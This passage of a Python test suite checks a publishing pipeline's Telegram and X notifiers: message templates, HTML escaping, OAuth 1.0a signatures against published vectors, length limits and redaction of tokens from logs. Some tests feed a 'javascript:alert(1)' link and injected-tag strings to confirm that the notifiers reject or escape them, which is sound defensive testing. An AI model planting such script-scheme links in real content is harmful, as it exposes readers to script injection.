        assert f"https://x.test/tools/{name}" in smap
    assert "../" not in index and "../" not in smap
    assert "no-extension" not in index and "no-extension" not in smap   # never written
    import xml.etree.ElementTree as ET
    assert len(ET.fromstring(smap)) == 4                                # parses; root + 3


def test_sitemap_filters_before_it_sorts():
    """The isinstance guard ran on sorted()'s OUTPUT, so the non-dict it was written
    for reached .get() first — and that raise skipped the index write above it."""
    rows = [{"page": "a.html", "date": "2026-01-01"}, "junk", None, 42]
    assert site.render_sitemap(rows).count("<url>") == 2       # root + the one real row
    assert site.render_index(rows).count('class="row"') == 1
    assert site.render_sitemap([]).endswith("</urlset>")


def test_the_kill_switch_can_be_flipped_from_the_environment(monkeypatch, tmp_path):
    """fv.setting returns an env var as a STRING and bool("false") is True, so the
    switch was un-flippable from Actions — receipts_check uses fv.flag for exactly
    this reason (spec #13 said 'matches receipts_check')."""
    monkeypatch.setattr(site, "CATALOG", tmp_path / "cat.json")
    monkeypatch.setenv("SITE_PAGES", "false")
    assert site.enabled() is False
    monkeypatch.setenv("SITE_PAGES", "true")
    assert site.enabled() is True
    monkeypatch.delenv("SITE_PAGES")
    monkeypatch.setattr(site.fv, "setting", _settings(site_pages="false"))
    assert site.enabled() is False                       # a string in config.json too


def test_catalog_merge_survives_a_scalar_body():
    """merge_file's caller in CI has no `|| true`; under `bash -e` a TypeError here
    aborts the whole state-save step — the 'lose all state' path CLAUDE.md names."""
    good = json.dumps([{"page": "a.html", "date": "2026-01-01"}])
    for junk in ("42", '"a string"', "null", "true", '{"page": "a.html"}'):
        out = sm.merge_file("state/tools_index.json", junk, good)
        assert json.loads(out) == [{"page": "a.html", "date": "2026-01-01"}], junk
        assert sm.merge_file("state/tools_index.json", good, junk) is not None


# =============================================================== v3-F.2: Telegram
from factverse import notify


class _Resp:
    """A requests.Response stand-in: status + json body, exactly what send() reads."""
    def __init__(self, status=200, body=None, text=""):
        self.status_code, self._body, self.text = status, (body or {"ok": True}), text

    def json(self):
        return self._body


def _row(**over):
    r = {"status": "PUBLISHED", "format": "tool", "title": "A Tool",
         "youtube_url": "https://youtube.com/watch?v=ABCDEFGHIJK",
         "publish_at": "2026-08-31T16:45:00Z", "timestamp": "2026-08-31T12:30:00"}
    r.update(over)
    return r


_NOW = _dt.datetime(2026, 8, 31, 16, 55)


def _raiser(name):
    def _boom(*a, **k):
        raise RuntimeError(f"{name} exploded")
    return _boom


def test_tool_message_is_the_locked_template(monkeypatch):
    """v3-F.2 #5: exactly 8 lines, <code> for the tap-to-copy command, the PAGE
    (not the PDF) as the cheat-sheet link, the video last."""
    monkeypatch.setattr(notify.site.fv, "setting", _settings(deliverable_base_url="https://x.test"))
    msg = notify.format_message(_row(), _entry())
    assert msg.split("\n") == [
        "\U0001F527 <b>A Tool</b>",
        "",
        "<code>pip install x</code>",
        "",
        "It does a thing.",
        "",
        "\U0001F4C4 Cheat sheet: https://x.test/tools/2026-08-31-a.html",
        "▶ https://youtube.com/watch?v=ABCDEFGHIJK",
    ]


def test_story_row_posts_title_and_link_only():
    """#4: the ledger carries no description, so a news/evergreen/roundup post has
    nothing else it can truthfully say - and saying nothing 6 days a week is worse."""
    msg = notify.format_message(_row(format="news", title="Big News"), None)
    assert msg == "\U0001F4F0 <b>Big News</b>\n\n▶ https://youtube.com/watch?v=ABCDEFGHIJK"


def test_message_escapes_every_interpolated_value(monkeypatch):
    """parse_mode=HTML: an unescaped '<' in a repo title is a broken message at best
    and an injected tag at worst. The command is a model-supplied string too."""
    monkeypatch.setattr(notify.site.fv, "setting", _settings())
    msg = notify.format_message(_row(title='A & B <b>x</b> "q"'),
                                _entry(command='sh -c "a && b" <in>', what="5 < 6 & rising"))
    assert "&amp;" in msg and "&lt;b&gt;x&lt;/b&gt;" in msg
    assert "<b>A &amp; B" in msg                       # our own tags survive
    assert msg.count("<code>") == 1 and "&lt;in&gt;" in msg
    assert "5 &lt; 6 &amp; rising" in msg
    # quote=False: Telegram mandates &/</> only, and a NUMERIC reference (&#x27;
    # for an apostrophe) is not something the Bot API promises to decode -
    # "OpenAI's" is the commonest shape a story title has.
    assert '"q"' in msg and "&quot;" not in msg and "&#x27;" not in msg
    assert notify.format_message(_row(title="OpenAI's agent"), None).startswith(
        "\U0001F4F0 <b>OpenAI's agent</b>")


def test_message_omits_a_section_it_has_no_value_for(monkeypatch):
    """A tool row whose PDF/page seam failed still posts its command and its video."""
    monkeypatch.setattr(notify.site.fv, "setting", _settings())
    msg = notify.format_message(_row(), _entry(command="", what="", page=""))
    assert msg == "\U0001F527 <b>A Tool</b>\n▶ https://youtube.com/watch?v=ABCDEFGHIJK"
    assert notify.format_message(_row(title=""), None) == ""      # no title -> no message
    assert notify.format_message({}, None) == "" and notify.format_message(None, None) == ""


def test_message_refuses_a_scheme_it_did_not_check(monkeypatch):
    """site.safe_link is the existing guard: html escaping does nothing about a
    scheme, and Telegram auto-links a bare URL wherever it lands."""
    monkeypatch.setattr(notify.site.fv, "setting", _settings())
    assert notify.format_message(_row(youtube_url="javascript:alert(1)"), _entry()) == ""
    msg = notify.format_message(_row(), _entry(page="javascript:alert(1)"))
    assert "javascript" not in msg and "\U0001F4C4" not in msg


def test_pick_row_only_takes_a_public_recent_unposted_video():
    """#3 - the five ways a row must be refused, and the one way it is taken."""
    assert notify.pick_row([], [], _NOW) is None
    assert notify.pick_row([_row(status="UPLOAD_FAILED"), _row(status="SKIPPED_DUPLICATE_DAY")],
                           [], _NOW) is None
    assert notify.pick_row([_row(youtube_url="")], [], _NOW) is None
    # still private: publishAt has not fired yet
    assert notify.pick_row([_row(publish_at="2026-08-31T17:45:00Z")], [], _NOW) is None
    # 40 h old: the first-ever run must not announce a video from the old ledger
    assert notify.pick_row([_row(publish_at="2026-08-30T00:00:00Z")], [], _NOW) is None
    assert notify.pick_row([_row()], ["https://youtube.com/watch?v=ABCDEFGHIJK"], _NOW) is None
    assert notify.pick_row([_row()], [], _NOW)["title"] == "A Tool"


def test_pick_row_takes_the_newest_and_skips_an_untimed_row():
    old = _row(title="Older", youtube_url="https://youtu.be/OLDOLDOLDOL",
               publish_at="2026-08-31T04:00:00Z")
    new = _row(title="Newer")
    assert notify.pick_row([new, old], [], _NOW)["title"] == "Newer"
    assert notify.pick_row([old, new], [], _NOW)["title"] == "Newer"
    # eligibility cannot be proven without a time -> refuse rather than guess
    assert notify.pick_row([_row(publish_at="", timestamp="")], [], _NOW) is None
    assert notify.pick_row([_row(publish_at="not-a-date", timestamp="also-not")], [], _NOW) is None
    # publish_at missing but timestamp present: record_run always writes one
    assert notify.pick_row([_row(publish_at="", timestamp="2026-08-31T16:00:00")], [], _NOW)


def test_load_rows_survives_a_corrupt_ledger_line(tmp_path):
    p = tmp_path / "runs.jsonl"
    p.write_text('{"status": "PUBLISHED"}\nnot json\n\n42\n{"status": "HELD"}\n', encoding="utf-8")
    rows = notify.load_rows(p)
    assert [r["status"] for r in rows] == ["PUBLISHED", "HELD"]
    assert notify.load_rows(tmp_path / "missing.jsonl") == []


def test_catalog_entry_joins_on_the_video_url():
    rows = [_entry(page="a.html", video_url="https://youtu.be/AAAAAAAAAAA"),
            _entry(page="b.html", video_url="https://youtu.be/BBBBBBBBBBB")]
    assert notify.catalog_entry("https://youtu.be/BBBBBBBBBBB", rows)["page"] == "b.html"
    assert notify.catalog_entry("https://youtu.be/CCCCCCCCCCC", rows) is None
    assert notify.catalog_entry("", rows) is None and notify.catalog_entry("x", []) is None


def test_send_posts_the_locked_payload(monkeypatch):
    """#6/#9: the video link is what previews - without link_preview_options
    Telegram previews the FIRST link in the message, which is the page."""
    seen = {}

    def fake_post(url, json=None, timeout=None):
        seen.update(url=url, payload=json, timeout=timeout)
        return _Resp()

    monkeypatch.setattr(notify.requests, "post", fake_post)
    assert notify.send("hello", "https://youtu.be/ABCDEFGHIJK", token="T0K", chat="@c") is True
    assert seen["url"] == "https://api.telegram.org/botT0K/sendMessage"
    assert seen["timeout"] == 20
    assert seen["payload"]["chat_id"] == "@c" and seen["payload"]["parse_mode"] == "HTML"
    assert seen["payload"]["text"] == "hello"
    assert seen["payload"]["link_preview_options"] == {
        "url": "https://youtu.be/ABCDEFGHIJK", "prefer_large_media": True}
    # nothing to say, or nowhere to say it -> no HTTP call at all
    calls = []
    monkeypatch.setattr(notify.requests, "post", lambda *a, **k: calls.append(1))
    assert notify.send("", "x", token="T", chat="@c") is False
    assert notify.send("hi", "x", token="", chat="@c") is False
    assert notify.send("hi", "x", token="T", chat="") is False
    assert calls == []


def test_send_retries_once_without_the_preview_field_on_400(monkeypatch):
    """A 400 is the request's shape, not the network: an API change should cost the
    preview, not the post. Exactly one retry - never a loop against a live API."""
    calls = []

    def fake_post(url, json=None, timeout=None):
        calls.append(dict(json))
        if len(calls) == 1:
            return _Resp(400, {"ok": False}, "Bad Request: unknown field")
        return _Resp()

    monkeypatch.setattr(notify.requests, "post", fake_post)
    assert notify.send("hi", "https://youtu.be/ABCDEFGHIJK", token="T", chat="@c") is True
    assert len(calls) == 2
    assert "link_preview_options" in calls[0] and "link_preview_options" not in calls[1]

    # a 400 with no preview field to drop is final
    hits = []

    def only_400(url, json=None, timeout=None):
        hits.append(1)
        return _Resp(400, {"ok": False}, "Bad Request")

    monkeypatch.setattr(notify.requests, "post", only_400)
    assert notify.send("hi", "", token="T", chat="@c") is False and len(hits) == 1


def test_send_never_calls_a_refusal_a_success(monkeypatch, capsys):
    """The _notify_review lesson (v3-C.2 #12): requests does NOT raise on 401/403,
    and a 200 can still carry ok:false. Announcing a post nobody received is worse
    than announcing none, because then nobody goes looking."""
    for resp in (_Resp(200, {"ok": False, "description": "chat not found"}),
                 _Resp(401, {"ok": False}, "Unauthorized"),
                 _Resp(403, {"ok": False}, "bot is not a member of the channel chat")):
        monkeypatch.setattr(notify.requests, "post",
                            lambda url, json=None, timeout=None, _r=resp: _r)
        assert notify.send("hi", "", token="T", chat="@c") is False
    out = capsys.readouterr().out
    assert out.count("telegram failed") == 3 and "HTTP 401" in out

    class _Junk(_Resp):
        def json(self):
            raise ValueError("not json")

    monkeypatch.setattr(notify.requests, "post", lambda url, json=None, timeout=None: _Junk(200))
    assert notify.send("hi", "", token="T", chat="@c") is False


def test_the_token_never_reaches_the_log(monkeypatch, capsys):
    """requests quotes the request URL inside its own exception message -
    'Max retries exceeded with url: /bot<TOKEN>/sendMessage' - and Actions logs are
    public. Actions masks secrets; a local run and a fork do not."""
    import requests as _rq
    tok = "123456:AAH-REAL-LOOKING-TOKEN"

    def boom(url, json=None, timeout=None):
        raise _rq.exceptions.ConnectionError(
            f"HTTPSConnectionPool(host='api.telegram.org'): Max retries exceeded "
            f"with url: /bot{tok}/sendMessage")

    monkeypatch.setattr(notify.requests, "post", boom)
    assert notify.send("hi", "", token=tok, chat="@c") is False
    out = capsys.readouterr().out
    assert tok not in out and "AAH-REAL-LOOKING-TOKEN" not in out
    assert "bot***" in out and "telegram failed" in out
    assert notify._redact(f"x {tok} y", tok) == "x *** y"
    assert notify._redact("nothing", "") == "nothing"


def test_main_is_a_no_op_when_it_is_switched_off_or_unconfigured(monkeypatch, capsys):
    """#7/#11: the seam costs nothing until the owner creates the secret, and the
    kill switch must be flippable from Actions (fv.flag, not fv.setting)."""
    calls = []
    monkeypatch.setattr(notify.requests, "post", lambda *a, **k: calls.append(1))
    monkeypatch.delenv("TELEGRAM_BOT_TOKEN", raising=False)
    monkeypatch.delenv("TELEGRAM_CHAT_ID", raising=False)
    monkeypatch.delenv("TELEGRAM", raising=False)
    _no_x(monkeypatch)
    assert notify.main() == 0 and calls == []
    assert "not configured" in capsys.readouterr().out

    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "T")
    monkeypatch.setenv("TELEGRAM_CHAT_ID", "@c")
    monkeypatch.setenv("TELEGRAM", "false")             # a string env var, not a bool
    assert notify.enabled() is False
    assert notify.main() == 0 and calls == []
    monkeypatch.delenv("TELEGRAM")
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(notify.fv, "setting", _settings(telegram="false"))
        assert notify.enabled() is False                # a string in config.json too


def test_main_records_a_url_only_after_a_successful_post(monkeypatch, tmp_path, capsys):
    """The whole idempotence contract: post once, remember it, never post it twice -
    and on a failure remember NOTHING, so the next firing may still try."""
    runs, state = tmp_path / "runs.jsonl", tmp_path / "notified.json"
    now = _dt.datetime.utcnow().isoformat(timespec="seconds")
    runs.write_text(json.dumps(_row(publish_at=now, timestamp=now)) + "\n", encoding="utf-8")
    monkeypatch.setattr(notify, "RUNS_LOG", runs)
    monkeypatch.setattr(notify, "NOTIFIED", state)
    monkeypatch.setattr(notify.site, "CATALOG", tmp_path / "cat.json")
    monkeypatch.setattr(notify.fv, "setting", _settings(telegram=True))
    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "T")
    monkeypatch.setenv("TELEGRAM_CHAT_ID", "@c")
    monkeypatch.delenv("TELEGRAM", raising=False)
    _no_x(monkeypatch)

    sent = []

    def _fail(text, link=""):
        sent.append((text, link))
        return False

    monkeypatch.setattr(notify, "send", _fail)
    assert notify.main() == 0
    assert len(sent) == 1 and not state.exists()        # a failure records nothing

    def _ok(text, link=""):
        sent.append((text, link))
        return True

    monkeypatch.setattr(notify, "send", _ok)
    assert notify.main() == 0
    assert notify.load_notified(state) == ["https://youtube.com/watch?v=ABCDEFGHIJK"]
    assert "Telegram: posted" in capsys.readouterr().out
    assert sent[-1][1] == "https://youtube.com/watch?v=ABCDEFGHIJK"   # the preview target

    assert notify.main() == 0                            # second firing: already sent
    assert len(sent) == 2 and "nothing new to post" in capsys.readouterr().out


def test_main_never_raises_and_never_fails_the_workflow(monkeypatch):
    """An unattended announcement job that exits non-zero turns the repo red for a
    message nobody missed. Every seam is stubbed to raise; main() still returns 0."""
    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "T")
    monkeypatch.setenv("TELEGRAM_CHAT_ID", "@c")
    monkeypatch.delenv("TELEGRAM", raising=False)
    _no_x(monkeypatch)
    for name in ("load_notified", "load_rows", "pick_row", "catalog_entry",
                 "format_message", "send", "save_notified"):
        with pytest.MonkeyPatch.context() as mp:
            mp.setattr(notify.fv, "setting", _settings(telegram=True))
            mp.setattr(notify, name, _raiser(name))
            assert notify.main() == 0, name


def test_notified_state_gets_the_both_halves_treatment():
    """The standing trap: a tracked file the run writes must be in BOTH
    state_merge.FILES and the workflow's stash list, or `checkout -B main
    origin/main` reverts it silently and every day re-posts the same video."""
    assert "state/notified.json" in sm.FILES
    root = Path(__file__).resolve().parents[1]
    pub = (root / ".github/workflows/publish.yml").read_text(encoding="utf-8")
    assert "state/notified.json" in pub
    nyml = (root / ".github/workflows/notify.yml").read_text(encoding="utf-8")
    assert "state/notified.json" in nyml and "python -m factverse.state_merge" in nyml
    # the post must happen BEFORE the state-save, or the URL is never remembered
    assert nyml.index("python -m factverse.notify") < nyml.index("python -m factverse.state_merge")
    # a list of strings: the generic ordered union is already the right semantics
    merged = json.loads(sm.merge_file("state/notified.json",
                                      json.dumps(["a", "b"]), json.dumps(["b", "c"])))
    assert sorted(merged) == ["a", "b", "c"]
    # a corrupt or scalar body must not raise inside a `bash -e` CI step
    for junk in ("42", "null", '"str"', "{}"):
        assert sm.merge_file("state/notified.json", junk, json.dumps(["a"])) is not None


def test_notified_state_is_capped_and_survives_corruption(tmp_path):
    p = tmp_path / "n.json"
    notify.save_notified([f"u{i}" for i in range(600)], p)
    kept = notify.load_notified(p)
    assert len(kept) == 500 and kept[0] == "u100" and kept[-1] == "u599"
    p.write_text("{not json", encoding="utf-8")
    assert notify.load_notified(p) == []
    p.write_text('["a", 42, null, "  "]', encoding="utf-8")
    assert notify.load_notified(p) == ["a"]
    assert notify.load_notified(tmp_path / "missing.json") == []


def test_message_can_never_exceed_the_bot_api_limit(monkeypatch):
    """sendMessage rejects >4096 chars with a 400 — and a 400 costs the ENTIRE post,
    i.e. a silent no-post day. A README-derived command and an LLM-written 'what' are
    both unbounded, so the optional blocks are shed; the title and the video link,
    which are the whole point of the message, always survive."""
    monkeypatch.setattr(notify.site.fv, "setting", _settings())
    msg = notify.format_message(_row(title="T" * 900),
                                _entry(command="c" * 5000, what="w" * 5000))
    assert len(msg) <= notify.MAX_TEXT
    assert msg.startswith("\U0001F527 <b>" + "T" * 300 + "</b>")
    assert msg.endswith("▶ https://youtube.com/watch?v=ABCDEFGHIJK")
    # an escaping-heavy payload (every char becomes 5) sheds by VALUE, not position:
    # the prose goes first, the command is the last thing to go
    big = notify.format_message(_row(), _entry(command="&" * 800, what="&" * 600))
    assert len(big) <= notify.MAX_TEXT and "<code>" in big and "Cheat sheet" not in big
    # and when even the command cannot fit, the title and the video still ship
    worst = notify.format_message(_row(title="&" * 300), _entry(command="&" * 800))
    assert len(worst) <= notify.MAX_TEXT and "<code>" not in worst
    assert worst.endswith("▶ https://youtube.com/watch?v=ABCDEFGHIJK")
    # nothing is ever cut mid-tag or mid-entity: the tags still balance
    for m in (msg, big):
        assert m.count("<b>") == m.count("</b>") and m.count("<code>") == m.count("</code>")


# ===================================================================== v3-F.3: X
# The four env vars are read straight off os.environ, and factverse.config loads
# a local .env into it at import — so a machine with real X credentials would
# otherwise make LIVE posts from the test suite.
_X_ENV = ("X_API_KEY", "X_API_SECRET", "X_ACCESS_TOKEN", "X_ACCESS_SECRET")


def _no_x(monkeypatch):
    for name in _X_ENV + ("TWITTER",):
        monkeypatch.delenv(name, raising=False)


def _with_x(monkeypatch, **over):
    vals = dict(zip(_X_ENV, ("CK", "CS", "AT", "ATS")))
    vals.update(over)
    for k, v in vals.items():
        monkeypatch.setenv(k, v)
    monkeypatch.delenv("TWITTER", raising=False)
    return tuple(vals[k] for k in _X_ENV)


class _XResp:
    """A requests.Response stand-in for the X endpoint: creation returns 201 with
    a `data.id`, and requests does NOT raise on 401/403."""
    def __init__(self, status=201, body=None, text=""):
        self.status_code = status
        self._body = {"data": {"id": "1234567890"}} if body is None else body
        self.text = text

    def json(self):
        return self._body


def test_oauth_matches_the_published_known_answer_vectors():
    """F.3 #4: hand-rolled OAuth 1.0a is only defensible if it is pinned to vectors
    somebody else published. Percent-encoding is where these go wrong, so the RFC
    vector is the one with a repeated key, a blank value, an '@' and an already-
    percent-encoded value in it."""
    # RFC 5849 section 3.4.1.1 base string. Uses errata 2550's corrected `a2=r b`
    # (the printed RFC shows `a%20b` in the result but `r b` in the request).
    rfc_params = [("a2", "r b"), ("a3", "2 q"), ("a3", "a"), ("b5", "=%3D"),
                  ("c@", ""), ("c2", ""),
                  ("oauth_consumer_key", "9djdj82h48djs9d2"),
                  ("oauth_nonce", "7d8f3e4a"),
                  ("oauth_signature_method", "HMAC-SHA1"),
                  ("oauth_timestamp", "137131201"),
                  ("oauth_token", "kkk9d7dh3k39sjv7")]
    assert notify.oauth_base_string("POST", "http://example.com/request", rfc_params) == (
        "POST&http%3A%2F%2Fexample.com%2Frequest&a2%3Dr%2520b%26a3%3D2%2520q%26a3%3Da"
        "%26b5%3D%253D%25253D%26c%2540%3D%26c2%3D%26oauth_consumer_key%3D9djdj82h48djs9d2"
        "%26oauth_nonce%3D7d8f3e4a%26oauth_signature_method%3DHMAC-SHA1"
        "%26oauth_timestamp%3D137131201%26oauth_token%3Dkkk9d7dh3k39sjv7")

    # Twitter's own "Creating a signature" worked example — the only published pair
    # that checks the HMAC too (RFC 5849's own oauth_signature is a placeholder).
    tw_params = [("status", "Hello Ladies + Gentlemen, a signed OAuth request!"),
                 ("include_entities", "true"),
                 ("oauth_consumer_key", "xvz1evFS4wEEPTGEFPHBog"),
                 ("oauth_nonce", "kYjzVBB8Y0ZFabxSWbWovY3uYSQ2pTgmZeNu2VS4cg"),
                 ("oauth_signature_method", "HMAC-SHA1"),
                 ("oauth_timestamp", "1318622958"),
                 ("oauth_token", "370773112-GmHxMAgYyLbNEtIKZeRNFsMKPR9EyMZeS9weJAEb"),
                 ("oauth_version", "1.0")]
    base = notify.oauth_base_string(
        "POST", "https://api.twitter.com/1.1/statuses/update.json", tw_params)
    assert base == (
        "POST&https%3A%2F%2Fapi.twitter.com%2F1.1%2Fstatuses%2Fupdate.json&include_entities"
        "%3Dtrue%26oauth_consumer_key%3Dxvz1evFS4wEEPTGEFPHBog%26oauth_nonce"
        "%3DkYjzVBB8Y0ZFabxSWbWovY3uYSQ2pTgmZeNu2VS4cg%26oauth_signature_method%3DHMAC-SHA1"
        "%26oauth_timestamp%3D1318622958%26oauth_token%3D370773112-GmHxMAgYyLbNEtIKZeRNFsMKPR9E"
        "yMZeS9weJAEb%26oauth_version%3D1.0%26status%3DHello%2520Ladies%2520%252B%2520Gentlemen"
        "%252C%2520a%2520signed%2520OAuth%2520request%2521")
    assert notify.oauth_signature(base, "kAcSOqF21Fu85e7zjz7ZN2U4ZRhfV3WpwPAoE3Z7kBw",
                                  "LswwdoUaIvS8ltyTt5jkRh4J50vUPVVHtR2YPi5kE") == \
        "hCtSmYh+iHYCEqBWrE7C7hYmtUk="
    # The signing key is pct(consumer)&pct(token): an empty token secret still keeps
    # the separator (the request-token case), and an already-encoded secret is
    # encoded AGAIN rather than passed through — the two are NOT the same key.
    import hmac as _h, hashlib as _hl, base64 as _b64
    for cs, ats in (("c s", ""), ("c%20s", "t/s")):
        key = f"{notify._pct(cs)}&{notify._pct(ats)}".encode()
        assert notify.oauth_signature("POST&a&b", cs, ats) == _b64.b64encode(
            _h.new(key, b"POST&a&b", _hl.sha1).digest()).decode()
    assert notify.oauth_signature("POST&a&b", "c s", "") != \
        notify.oauth_signature("POST&a&b", "c%20s", "")
    assert notify._pct("a b~c-d_e.f/g") == "a%20b~c-d_e.f%2Fg"


def test_oauth_header_is_signed_and_never_repeats_a_nonce():
    """The header carries every oauth_* field plus the signature, each value
    percent-encoded inside quotes. A fixed nonce+timestamp makes it deterministic;
    without them two calls must differ, or X rejects the second as a replay."""
    h = notify.oauth_header("POST", notify.X_API, ("CK", "CS", "AT", "ATS"),
                            nonce="NONCE1", timestamp="1700000000")
    assert h.startswith("OAuth ")
    for field in ("oauth_consumer_key=\"CK\"", "oauth_token=\"AT\"",
                  "oauth_nonce=\"NONCE1\"", "oauth_timestamp=\"1700000000\"",
                  "oauth_signature_method=\"HMAC-SHA1\"", "oauth_version=\"1.0\""):
        assert field in h, field
    assert "oauth_signature=\"" in h and "%3D" in h.split('oauth_signature="')[1]
    assert h == notify.oauth_header("POST", notify.X_API, ("CK", "CS", "AT", "ATS"),
                                    nonce="NONCE1", timestamp="1700000000")
    # the body is NOT signed (X v2 is JSON, and OAuth 1.0a only folds a
    # form-encoded body in), so the signature depends on method + URL + oauth only
    a = notify.oauth_header("POST", notify.X_API, ("CK", "CS", "AT", "ATS"))
    b = notify.oauth_header("POST", notify.X_API, ("CK", "CS", "AT", "ATS"))
    assert a != b


def test_weighted_len_counts_the_way_x_counts():
    """F.3 #8: X's limit is 280 WEIGHTED chars. len() would ship posts the API
    refuses with 'Text is too long' — every emoji is 2, and so is every CJK char."""
    assert notify.weighted_len("abc") == 3
    assert notify.weighted_len("") == 0 and notify.weighted_len(None) == 0
    # a URL is 23 whatever its length: t.co rewrites it
    assert notify.weighted_len("https://x.test/" + "a" * 200) == 23
    assert notify.weighted_len("https://a.b") == 23
    assert notify.weighted_len("a https://x.test/" + "q" * 99 + " b") == 1 + 23 + 1 + 2
    assert notify.weighted_len("\U0001F527") == 2 and notify.weighted_len("\U0001F4F0") == 2
    assert notify.weighted_len("日本") == 4          # CJK
    assert notify.weighted_len("…") == 1                # the ellipsis we append
    assert notify.weighted_len("café") == 4             # Latin-1 is inside 0-4351


def test_tool_post_is_the_locked_template(monkeypatch):
    """F.3 #6: 6 lines, the command bare (X has no markup and no tap-to-copy), the
    PAGE above the video, and no hashtags."""
    monkeypatch.setattr(notify.site.fv, "setting", _settings(deliverable_base_url="https://x.test"))
    post = notify.format_post(_row(), _entry())
    assert post.split("\n") == [
        "\U0001F527 A Tool",
        "",
        "pip install x",
        "",
        "\U0001F4C4 https://x.test/tools/2026-08-31-a.html",
        "▶ https://youtube.com/watch?v=ABCDEFGHIJK",
    ]
    assert "#" not in post and "<" not in post
    assert notify.weighted_len(post) <= notify.MAX_POST


def test_story_post_is_the_locked_template():
    """F.3 #7: the ledger carries no description, so a story row has nothing else
    truthful to say — and an apostrophe stays an apostrophe, because there is
    nothing to escape for."""
    post = notify.format_post(_row(format="news", title="OpenAI's agent SDK"), None)
    assert post.split("\n") == ["\U0001F4F0 OpenAI's agent SDK", "",
                                "▶ https://youtube.com/watch?v=ABCDEFGHIJK"]
    assert notify.format_post(_row(title=""), None) == ""
    assert notify.format_post({}, None) == "" and notify.format_post(None, None) == ""


def test_post_omits_a_section_it_has_no_truthful_value_for(monkeypatch):
    monkeypatch.setattr(notify.site.fv, "setting", _settings())
    post = notify.format_post(_row(), _entry(command="", page=""))
    assert post.split("\n") == ["\U0001F527 A Tool", "",
                                "▶ https://youtube.com/watch?v=ABCDEFGHIJK"]


def test_post_never_carries_a_scheme_it_did_not_check(monkeypatch):
    """The catalog is merged state read back off origin/main, and `page` is derived
    from model output. site.safe_link is the same guard the site and screencap use."""
    monkeypatch.setattr(notify.site.fv, "setting", _settings())
    assert notify.format_post(_row(youtube_url="javascript:alert(1)"), _entry()) == ""
    post = notify.format_post(_row(), _entry(page="javascript:alert(1)"))
    assert "javascript" not in post and "\U0001F4C4" not in post
    assert post.endswith("▶ https://youtube.com/watch?v=ABCDEFGHIJK")


def test_post_sheds_by_value_and_only_then_cuts_the_title(monkeypatch):
    """F.3 #9: the page link goes first, the command second, the title last — and
    the title cut is a real slice, which is safe here (plain text) and was not safe
    in the Telegram body, where a cut mid-tag is a 400 of its own."""
    monkeypatch.setattr(notify.site.fv, "setting", _settings(deliverable_base_url="https://x.test"))
    video = "▶ https://youtube.com/watch?v=ABCDEFGHIJK"

    # 0. under the limit nothing is shed at all
    whole = notify.format_post(_row(), _entry(command="c" * 200))
    assert notify.weighted_len(whole) <= notify.MAX_POST and "📄" in whole

    # 1. one char over, and the page link is the first thing to go
    p1 = notify.format_post(_row(), _entry(command="c" * 240))
    assert notify.weighted_len(p1) <= notify.MAX_POST
    assert "c" * 200 in p1 and "\U0001F4C4" not in p1 and p1.endswith(video)

    # 2. then the command
    p2 = notify.format_post(_row(title="T" * 200), _entry(command="c" * 200))
    assert notify.weighted_len(p2) <= notify.MAX_POST
    assert "ccc" not in p2 and "\U0001F4C4" not in p2 and p2.endswith(video)
    assert p2.startswith("\U0001F527 " + "T" * 200)          # the title is untouched

    # 3. only when nothing optional is left is the title itself cut, on a word
    #    boundary, with a single ellipsis — and the video link always survives
    p3 = notify.format_post(_row(title="word " * 120), _entry(command="c" * 200))
    assert notify.weighted_len(p3) <= notify.MAX_POST
    assert p3.startswith("\U0001F527 word word") and p3.endswith(video)
    assert p3.count("…") == 1 and p3.split("\n")[0].endswith("word…")

    # 4. a title with no spaces at all still fits, and so does a CJK one (2 apiece).
    #    The URL cases are the ones a per-character cut gets wrong on its own:
    #    weighted_len charges a URL 23 whatever its length, so a title carrying a
    #    SHORT url measures more as a whole than as the sum of its characters.
    for title in ("A" * 600, "日" * 400, "\U0001F600" * 300,
                  "https://a.io " * 40, ("word " * 60 + "https://a.io ") * 3,
                  "https://a.io" + "B" * 400):
        post = notify.format_post(_row(title=title), _entry())
        assert notify.weighted_len(post) <= notify.MAX_POST, title[:4]
        assert post.endswith(video)


def test_send_x_posts_the_locked_payload(monkeypatch):
    """F.3 #5: POST /2/tweets with a JSON body and an OAuth 1.0a header."""
    seen = {}

    def fake_post(url, json=None, headers=None, timeout=None):
        seen.update(url=url, payload=json, headers=headers or {}, timeout=timeout)
        return _XResp()

    monkeypatch.setattr(notify.requests, "post", fake_post)
    assert notify.send_x("hello", ("CK", "CS", "AT", "ATS")) is True
    assert seen["url"] == "https://api.x.com/2/tweets" and seen["timeout"] == 20
    assert seen["payload"] == {"text": "hello"}
    assert seen["headers"]["Authorization"].startswith("OAuth ")
    assert seen["headers"]["Content-Type"] == "application/json"

    # nothing to say, or no credential to say it with -> no HTTP call at all
    calls = []
    monkeypatch.setattr(notify.requests, "post", lambda *a, **k: calls.append(1))
    assert notify.send_x("", ("CK", "CS", "AT", "ATS")) is False
    for i in range(4):
        creds = ["CK", "CS", "AT", "ATS"]
        creds[i] = ""
        assert notify.send_x("hi", tuple(creds)) is False, i
    # a malformed credential tuple is "unconfigured", not a crash
    for bad in ((), ("CK",), ("CK", "CS", "AT", "ATS", "EXTRA"), 42):
        assert notify.send_x("hi", bad) is False, bad
    assert calls == []


def test_send_x_never_calls_a_refusal_a_success_and_never_retries(monkeypatch, capsys):
    """X answers a repeated post with 403 duplicate-content, so a retry on a call
    that may have half-succeeded is how one video becomes two posts."""
    for resp in (_XResp(403, {"detail": "duplicate content"}, "Forbidden"),
                 _XResp(401, {"title": "Unauthorized"}, "Unauthorized"),
                 _XResp(200, {"data": {}}),               # 200 with no id
                 _XResp(201, {"errors": [{"message": "nope"}]}),
                 _XResp(201, {"data": "not-a-dict"})):
        hits = []

        def one(url, json=None, headers=None, timeout=None, _r=resp):
            hits.append(1)
            return _r

        monkeypatch.setattr(notify.requests, "post", one)
        assert notify.send_x("hi", ("CK", "CS", "AT", "ATS")) is False
        assert hits == [1]                                # exactly one call, ever
    out = capsys.readouterr().out
    assert out.count("x failed") == 5 and "HTTP 403" in out and "HTTP 401" in out

    class _Junk(_XResp):
        def json(self):
            raise ValueError("not json")

    monkeypatch.setattr(notify.requests, "post",
                        lambda url, json=None, headers=None, timeout=None: _Junk(201))
    assert notify.send_x("hi", ("CK", "CS", "AT", "ATS")) is False


def test_the_x_credentials_never_reach_the_log(monkeypatch, capsys):
    """Actions masks its own secrets; a local run and a fork do not. The four
